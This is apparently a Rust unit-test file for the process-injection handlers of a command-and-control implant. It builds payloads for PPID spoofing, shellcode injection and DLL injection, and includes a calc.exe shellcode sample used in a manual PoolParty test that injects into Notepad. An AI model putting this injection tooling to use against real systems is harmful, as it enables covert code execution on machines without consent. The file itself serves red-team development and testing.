use std::collections::HashMap;

use super::assert_error_response;
use super::flatten_chunks;

use red_cell_common::demon::{DemonCommand, DemonInjectError, DemonInjectWay, DemonPackage};

use super::super::dispatch;
#[cfg(windows)]
use super::super::inject::poolparty_inject_shellcode;
use super::super::inject::{
    handle_inject_dll, handle_inject_shellcode, handle_proc_ppid_spoof, handle_spawn_dll,
    inject_status_response,
};
use crate::config::SpecterConfig;
use crate::download::DownloadTracker;
use crate::job::JobStore;
use crate::token::TokenVault;

/// Upstream poolparty-oxide example shellcode (starts `calc.exe`), used only
/// by the ignored manual integration test below.
#[cfg(windows)]
const POOLPARTY_SAMPLE_SHELLCODE: &[u8] = &[
    0x50, 0x51, 0x52, 0x53, 0x56, 0x57, 0x55, 0x6A, 0x60, 0x5A, 0x68, 0x63, 0x61, 0x6C, 0x63, 0x54,
    0x59, 0x48, 0x83, 0xEC, 0x28, 0x65, 0x48, 0x8B, 0x32, 0x48, 0x8B, 0x76, 0x18, 0x48, 0x8B, 0x76,
    0x10, 0x48, 0xAD, 0x48, 0x8B, 0x30, 0x48, 0x8B, 0x7E, 0x30, 0x03, 0x57, 0x3C, 0x8B, 0x5C, 0x17,
    0x28, 0x8B, 0x74, 0x1F, 0x20, 0x48, 0x01, 0xFE, 0x8B, 0x54, 0x1F, 0x24, 0x0F, 0xB7, 0x2C, 0x17,
    0x8D, 0x52, 0x02, 0xAD, 0x81, 0x3C, 0x07, 0x57, 0x69, 0x6E, 0x45, 0x75, 0xEF, 0x8B, 0x74, 0x1F,
    0x1C, 0x48, 0x01, 0xFE, 0x8B, 0x34, 0xAE, 0x48, 0x01, 0xF7, 0x6A, 0x01, 0x5A, 0xFF, 0xD7, 0x48,
    0x83, 0xC4, 0x30, 0x5D, 0x5F, 0x5E, 0x5B, 0x5A, 0x59, 0x58, 0xC3,
];

#[cfg(windows)]
#[allow(unsafe_code)]
fn process_ids_by_name(name: &str) -> Vec<u32> {
    use windows_sys::Win32::Foundation::{CloseHandle, INVALID_HANDLE_VALUE};
    use windows_sys::Win32::System::Diagnostics::ToolHelp::{
        CreateToolhelp32Snapshot, PROCESSENTRY32W, Process32FirstW, Process32NextW,
        TH32CS_SNAPPROCESS,
    };

    let snapshot = unsafe { CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0) };
    if snapshot == INVALID_HANDLE_VALUE || snapshot.is_null() {
        return Vec::new();
    }
    let mut entry: PROCESSENTRY32W = unsafe { std::mem::zeroed() };
    entry.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
    let mut ids = Vec::new();
    let mut ok = unsafe { Process32FirstW(snapshot, &mut entry) } != 0;
    while ok {
        let len = entry.szExeFile.iter().position(|&ch| ch == 0).unwrap_or(entry.szExeFile.len());
        let exe = String::from_utf16_lossy(&entry.szExeFile[..len]);
        if exe.eq_ignore_ascii_case(name) {
            ids.push(entry.th32ProcessID);
        }
        ok = unsafe { Process32NextW(snapshot, &mut entry) } != 0;
    }
    unsafe { CloseHandle(snapshot) };
    ids
}

#[cfg(windows)]
#[allow(unsafe_code)]
fn terminate_pid(pid: u32) {
    use windows_sys::Win32::Foundation::CloseHandle;
    use windows_sys::Win32::System::Threading::{OpenProcess, PROCESS_TERMINATE, TerminateProcess};

    let handle = unsafe { OpenProcess(PROCESS_TERMINATE, 0, pid) };
    if !handle.is_null() {
        unsafe {
            TerminateProcess(handle, 1);
            CloseHandle(handle);
        }
    }
}

// ── Process injection tests ─────────────────────────────────────────────

/// Build a `CommandProcPpidSpoof` payload: LE u32 PID.
fn ppid_spoof_payload(ppid: u32) -> Vec<u8> {
    ppid.to_le_bytes().to_vec()
}

/// Build a `CommandInjectShellcode` payload for the Inject way.
fn inject_shellcode_inject_payload(
    method: u32,
    x64: u32,
    shellcode: &[u8],
    args: &[u8],
    pid: u32,
) -> Vec<u8> {
    let mut v = Vec::new();
    v.extend_from_slice(&u32::from(DemonInjectWay::Inject).to_le_bytes());
    v.extend_from_slice(&method.to_le_bytes());
    v.extend_from_slice(&x64.to_le_bytes());
    // shellcode (length-prefixed)
    v.extend_from_slice(&(shellcode.len() as u32).to_le_bytes());
    v.extend_from_slice(shellcode);
    // args (length-prefixed)
    v.extend_from_slice(&(args.len() as u32).to_le_bytes());
    v.extend_from_slice(args);
    // target PID
    v.extend_from_slice(&pid.to_le_bytes());
    v
}

/// Build a `CommandInjectShellcode` payload for the Spawn way (no PID).
fn inject_shellcode_spawn_payload(method: u32, x64: u32, shellcode: &[u8], args: &[u8]) -> Vec<u8> {
    let mut v = Vec::new();
    v.extend_from_slice(&u32::from(DemonInjectWay::Spawn).to_le_bytes());
    v.extend_from_slice(&method.to_le_bytes());
    v.extend_from_slice(&x64.to_le_bytes());
    v.extend_from_slice(&(shellcode.len() as u32).to_le_bytes());
    v.extend_from_slice(shellcode);
    v.extend_from_slice(&(args.len() as u32).to_le_bytes());
    v.extend_from_slice(args);
    v
}

/// Build a `CommandInjectDll` payload.
fn inject_dll_payload(
    technique: u32,
    pid: u32,
    loader: &[u8],
    dll: &[u8],
    params: &[u8],
) -> Vec<u8> {
    let mut v = Vec::new();
    v.extend_from_slice(&technique.to_le_bytes());
    v.extend_from_slice(&pid.to_le_bytes());
    v.extend_from_slice(&(loader.len() as u32).to_le_bytes());
    v.extend_from_slice(loader);
    v.extend_from_slice(&(dll.len() as u32).to_le_bytes());
    v.extend_from_slice(dll);
    v.extend_from_slice(&(params.len() as u32).to_le_bytes());
    v.extend_from_slice(params);
    v
}

/// Build a `CommandSpawnDll` payload.
fn spawn_dll_payload(loader: &[u8], dll: &[u8], args: &[u8]) -> Vec<u8> {
    let mut v = Vec::new();
    v.extend_from_slice(&(loader.len() as u32).to_le_bytes());
    v.extend_from_slice(loader);
    v.extend_from_slice(&(dll.len() as u32).to_le_bytes());
    v.extend_from_slice(dll);
    v.extend_from_slice(&(args.len() as u32).to_le_bytes());
    v.extend_from_slice(args);
    v
}

// ── CommandProcPpidSpoof ─────────────────────────────────────────────────

#[test]
fn handle_proc_ppid_spoof_updates_config() {
    let mut config = SpecterConfig::default();
    assert!(config.ppid_spoof.is_none());

    let payload = ppid_spoof_payload(1234);
    let result = handle_proc_ppid_spoof(&payload, &mut config);

    assert_eq!(config.ppid_spoof, Some(1234));

    let resp = flatten_chunks(result);
    assert_eq!(resp.command_id, u32::from(DemonCommand::CommandProcPpidSpoof));

    // Response payload: LE u32 PPID.
    assert_eq!(resp.payload.len(), 4);
    let ppid = u32::from_le_bytes(resp.payload[..4].try_into().unwrap());
    assert_eq!(ppid, 1234);
}

#[test]
fn handle_proc_ppid_spoof_empty_payload_returns_error() {
    let mut config = SpecterConfig::default();
    let result = handle_proc_ppid_spoof(&[], &mut config);
    assert_error_response(result, "failed to parse PPID");
    assert!(config.ppid_spoof.is_none());
}

#[test]
fn dispatch_routes_proc_ppid_spoof() {
    let mut config = SpecterConfig::default();
    let mut vault = TokenVault::new();
    let mut downloads = DownloadTracker::new();
    let payload = ppid_spoof_payload(5678);
    let package = DemonPackage::new(DemonCommand::CommandProcPpidSpoof, 1, payload);
    let result = dispatch(
        &package,
        &mut config,
        &mut vault,
        &mut downloads,
        &mut HashMap::new(),
        &mut JobStore::new(),
        &mut Vec::new(),
        &crate::coffeeldr::new_bof_output_queue(),
    );
    let _ = flatten_chunks(result);
    assert_eq!(config.ppid_spoof, Some(5678));
}

// ── CommandInjectShellcode ───────────────────────────────────────────────

#[test]
fn handle_inject_shellcode_inject_returns_response() {
    let shellcode = &[0x90, 0x90, 0xCC];
    let args = &[0x41, 0x42];
    let payload = inject_shellcode_inject_payload(0, 1, shellcode, args, 4444);
    let result = handle_inject_shellcode(&payload, 1, &SpecterConfig::default());

    let resp = flatten_chunks(result);
    assert_eq!(resp.command_id, u32::from(DemonCommand::CommandInjectShellcode));
    assert_eq!(resp.payload.len(), 4);

    // On non-Windows: status should be Failed (1).
    if !cfg!(windows) {
        let status = u32::from_le_bytes(resp.payload[..4].try_into().unwrap());
        assert_eq!(status, u32::from(DemonInjectError::Failed));
    }
}

#[test]
fn handle_inject_shellcode_spawn_returns_response() {
    let shellcode = &[0xCC];
    let payload = inject_shellcode_spawn_payload(0, 1, shellcode, &[]);
    let result = handle_inject_shellcode(&payload, 1, &SpecterConfig::default());

    let resp = flatten_chunks(result);
    assert_eq!(resp.command_id, u32::from(DemonCommand::CommandInjectShellcode));
    assert_eq!(resp.payload.len(), 4);
}

/// `inject_technique=1` 只在 Inject 路径尝试 poolparty；无效目标必须回退 classic
/// BOF，并返回 classic 的 InvalidParam 状态，而不是把 poolparty 错误当最终结果。
#[cfg(windows)]
#[test]
fn poolparty_backend_invalid_target_falls_back_to_classic_bof() {
    let mut config = SpecterConfig::default();
    config.inject_technique = 1;
    let payload = inject_shellcode_inject_payload(0, 1, &[0x90], &[], 0);
    let result = handle_inject_shellcode(&payload, 1, &config);
    let resp = flatten_chunks(result);
    assert_eq!(resp.command_id, u32::from(DemonCommand::CommandInjectShellcode));
    assert_eq!(resp.payload.len(), 4);
    let status = u32::from_le_bytes(resp.payload[..4].try_into().unwrap());
    assert_eq!(status, u32::from(DemonInjectError::InvalidParam));
}

/// 手动集成：Agent 生产使用的 `poolparty_inject_shellcode` 对临时 Notepad 注入
/// 上游示例 shellcode，期望出现新的 calc.exe。`#[ignore]` 避免常规测试弹出进程。
#[cfg(windows)]
#[test]
#[ignore = "manual integration: spawns Notepad and launches calc via PoolParty"]
fn poolparty_agent_end_to_end_injects_temp_notepad() {
    let before_calc = process_ids_by_name("calc.exe");
    let mut notepad = std::process::Command::new("notepad.exe").spawn().expect("spawn notepad.exe");
    std::thread::sleep(std::time::Duration::from_millis(1500));
    assert!(notepad.try_wait().expect("poll notepad").is_none(), "notepad exited early");
    let target_pid = notepad.id();
    let payload =
        inject_shellcode_inject_payload(0, 1, POOLPARTY_SAMPLE_SHELLCODE, &[], target_pid);

    let injection = poolparty_inject_shellcode(&payload);
    let mut new_calc = Vec::new();
    if injection.is_ok() {
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(8);
        while std::time::Instant::now() < deadline {
            new_calc = process_ids_by_name("calc.exe")
                .into_iter()
                .filter(|pid| !before_calc.contains(pid))
                .collect();
            if !new_calc.is_empty() {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(200));
        }
    }

    let _ = notepad.kill();
    let _ = notepad.wait();
    for pid in &new_calc {
        terminate_pid(*pid);
    }

    assert!(
        injection.is_ok(),
        "poolparty backend failed for temporary Notepad pid {target_pid}: {injection:?}"
    );
    assert_eq!(injection.unwrap(), DemonInjectError::Success);
    assert!(!new_calc.is_empty(), "poolparty returned success but no calc.exe appeared");
}

#[test]
fn handle_inject_shellcode_empty_payload_returns_error() {
    let result = handle_inject_shellcode(&[], 1, &SpecterConfig::default());
    // Windows 只走内联执行：空入参由 BOF 判失败，响应是可读错误文本。
    assert_error_response(result, "内联执行失败");
}

#[test]
fn dispatch_routes_inject_shellcode() {
    let mut config = SpecterConfig::default();
    let mut vault = TokenVault::new();
    let mut downloads = DownloadTracker::new();
    let payload = inject_shellcode_inject_payload(0, 1, &[0x90], &[], 1234);
    let package = DemonPackage::new(DemonCommand::CommandInjectShellcode, 1, payload);
    let result = dispatch(
        &package,
        &mut config,
        &mut vault,
        &mut downloads,
        &mut HashMap::new(),
        &mut JobStore::new(),
        &mut Vec::new(),
        &crate::coffeeldr::new_bof_output_queue(),
    );
    let _ = flatten_chunks(result);
}

// ── CommandInjectDll ─────────────────────────────────────────────────────

#[test]
fn handle_inject_dll_returns_response() {
    let loader = &[0xCC, 0xDD, 0xEE];
    let dll = &[0x4D, 0x5A, 0x90, 0x00];
    let params = b"test-param";
    let payload = inject_dll_payload(0, 1234, loader, dll, params);
    let result = handle_inject_dll(&payload, 1, 0);

    let resp = flatten_chunks(result);
    assert_eq!(resp.command_id, u32::from(DemonCommand::CommandInjectDll));
    assert_eq!(resp.payload.len(), 4);

    if !cfg!(windows) {
        let status = u32::from_le_bytes(resp.payload[..4].try_into().unwrap());
        assert_eq!(status, u32::from(DemonInjectError::Failed));
    }
}

#[test]
fn handle_inject_dll_empty_payload_returns_invalid_param() {
    let result = handle_inject_dll(&[], 1, 0);
    let resp = flatten_chunks(result);
    let status = u32::from_le_bytes(resp.payload[..4].try_into().unwrap());
    assert_eq!(status, u32::from(DemonInjectError::InvalidParam));
}

#[test]
fn dispatch_routes_inject_dll() {
    let mut config = SpecterConfig::default();
    let mut vault = TokenVault::new();
    let mut downloads = DownloadTracker::new();
    let payload = inject_dll_payload(0, 999, &[0xCC], &[0x4D, 0x5A], b"arg");
    let package = DemonPackage::new(DemonCommand::CommandInjectDll, 1, payload);
    let result = dispatch(
        &package,
        &mut config,
        &mut vault,
        &mut downloads,
        &mut HashMap::new(),
        &mut JobStore::new(),
        &mut Vec::new(),
        &crate::coffeeldr::new_bof_output_queue(),
    );
    let _ = flatten_chunks(result);
}

// ── CommandSpawnDll ──────────────────────────────────────────────────────

#[test]
fn handle_spawn_dll_returns_response() {
    let loader = &[0x11, 0x22, 0x33];
    let dll = &[0x4D, 0x5A];
    let args = b"spawn-args";
    let payload = spawn_dll_payload(loader, dll, args);
    let result = handle_spawn_dll(&payload, 1, 0);

    let resp = flatten_chunks(result);
    assert_eq!(resp.command_id, u32::from(DemonCommand::CommandSpawnDll));
    assert_eq!(resp.payload.len(), 4);

    if !cfg!(windows) {
        let status = u32::from_le_bytes(resp.payload[..4].try_into().unwrap());
        assert_eq!(status, u32::from(DemonInjectError::Failed));
    }
}

#[test]
fn handle_spawn_dll_empty_payload_returns_invalid_param() {
    let result = handle_spawn_dll(&[], 1, 0);
    let resp = flatten_chunks(result);
    let status = u32::from_le_bytes(resp.payload[..4].try_into().unwrap());
    assert_eq!(status, u32::from(DemonInjectError::InvalidParam));
}

#[test]
fn dispatch_routes_spawn_dll() {
    let mut config = SpecterConfig::default();
    let mut vault = TokenVault::new();
    let mut downloads = DownloadTracker::new();
    let payload = spawn_dll_payload(&[0xAA], &[0xBB], b"args");
    let package = DemonPackage::new(DemonCommand::CommandSpawnDll, 1, payload);
    let result = dispatch(
        &package,
        &mut config,
        &mut vault,
        &mut downloads,
        &mut HashMap::new(),
        &mut JobStore::new(),
        &mut Vec::new(),
        &crate::coffeeldr::new_bof_output_queue(),
    );
    let _ = flatten_chunks(result);
}

// ── inject_status_response helper ────────────────────────────────────────

#[test]
fn inject_status_response_encodes_le() {
    let result =
        inject_status_response(DemonCommand::CommandInjectShellcode, DemonInjectError::Success);
    let resp = flatten_chunks(result);
    assert_eq!(resp.payload, 0u32.to_le_bytes());
}

#[test]
fn inject_status_response_failed() {
    let result = inject_status_response(DemonCommand::CommandInjectDll, DemonInjectError::Failed);
    let resp = flatten_chunks(result);
    assert_eq!(resp.payload, 1u32.to_le_bytes());
}

#[test]
fn inject_status_response_arch_mismatch() {
    let result = inject_status_response(
        DemonCommand::CommandSpawnDll,
        DemonInjectError::ProcessArchMismatch,
    );
    let resp = flatten_chunks(result);
    assert_eq!(resp.payload, 3u32.to_le_bytes());
}
